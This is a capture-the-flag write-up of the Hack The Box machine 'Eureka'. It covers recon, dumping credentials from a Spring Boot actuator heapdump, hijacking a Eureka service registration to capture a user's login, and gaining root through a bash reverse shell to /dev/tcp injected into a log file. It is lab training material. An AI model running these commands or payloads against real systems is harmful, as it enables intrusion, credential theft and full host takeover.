# Eureka

> Imported from `/mnt/hgfs/CTF/HTB/Eureka.pdf`
> Category: `web`

## Page 1

Eureka
Recon
  Port scanning shows 3 open tcp ports, 22, 80 and 8761.
  10.10.11.66 redirects to furni.htb, added to /etc/hosts
  As port 8761, I googled the port and it is related to springboot
  Used seclists springboot wordlist to fuzz furni.htb
  ffuf -w /opt/wordlists/SecLists/Discovery/Web-Content/spring-boot.txt -u
  http://furni.htb/FUZZ shows a lot of exposed files in /actuator/* directory.
  Downloaded http://furni.htb/actuator/heapdump


Initial Foothold
  Using strings and grep we got password of user oscar


 strings heapdump |grep "password="
 {password=0sc@r190_S0l!dP@sswd, user=oscar190}!


  We also get another username password


 strings heapdump |grep PWD
 http://EurekaSrvr:0scarPWDisTheB3st@localhost:8761/eureka/!


  SSH Port Forward 8761 to yourself:


 ssh -L 8761:localhost:8761 oscar190@10.10.11.66
 Password: 0sc@r190_S0l!dP@sswd



Priviledge Escalation 1
  Now you have access to Eureka Admin http://localhost:8761
  Start netcat listner to receive connection nc -lvnp 8081
  Register a malicious fake service
  Register a "new" instance like (Change YOURIP to your tun0 ip)

## Page 2

curl -X POST
 http://EurekaSrvr:0scarPWDisTheB3st@127.0.0.1:8761/eureka/apps/USER-
 MANAGEMENT-SERVICE -H 'Content-Type: application/json' -d '{
   "instance": {
     "instanceId": "USER-MANAGEMENT-SERVICE",
     "hostName": "YOURIP",
     "app": "USER-MANAGEMENT-SERVICE",
     "ipAddr": "YOURIP",
     "vipAddress": "USER-MANAGEMENT-SERVICE",
     "secureVipAddress": "USER-MANAGEMENT-SERVICE",
     "status": "UP",
     "port": { "$": 8081, "@enabled": "true" },
     "dataCenterInfo": {
       "@class": "com.netflix.appinfo.InstanceInfo$DefaultDataCenterInfo",
       "name": "MyOwn"
     }
   }
 }'


  You are impersonating USER-MANAGEMENT-SERVICE
  Wait for 2 minutes to get connection in your netcat with credentials, username miranda-
  wise and password IL!veT0Be&BeT0L0ve .
  Now ssh using those credentials


 ssh miranda-wise@10.10.11.66
 pass : IL!veT0Be&BeT0L0ve
 cat user.txt



Priviledge Escalation 2 rooting
  then in attacker machine


 nc -nlvp 9999


  then in ssh shell of the target


 rm -f /var/www/web/user-management-service/log/application.log
 echo 'HTTP Status: x[$(/bin/bash -i >& /dev/tcp/<YOUR-IP>/9999 0>&1)]' >
 /var/www/web/user-management-service/log/application.log


  wait for two minutes, you will get root shell in your listener

## Page 3

Now just cat /root/root.txt in netcat shell
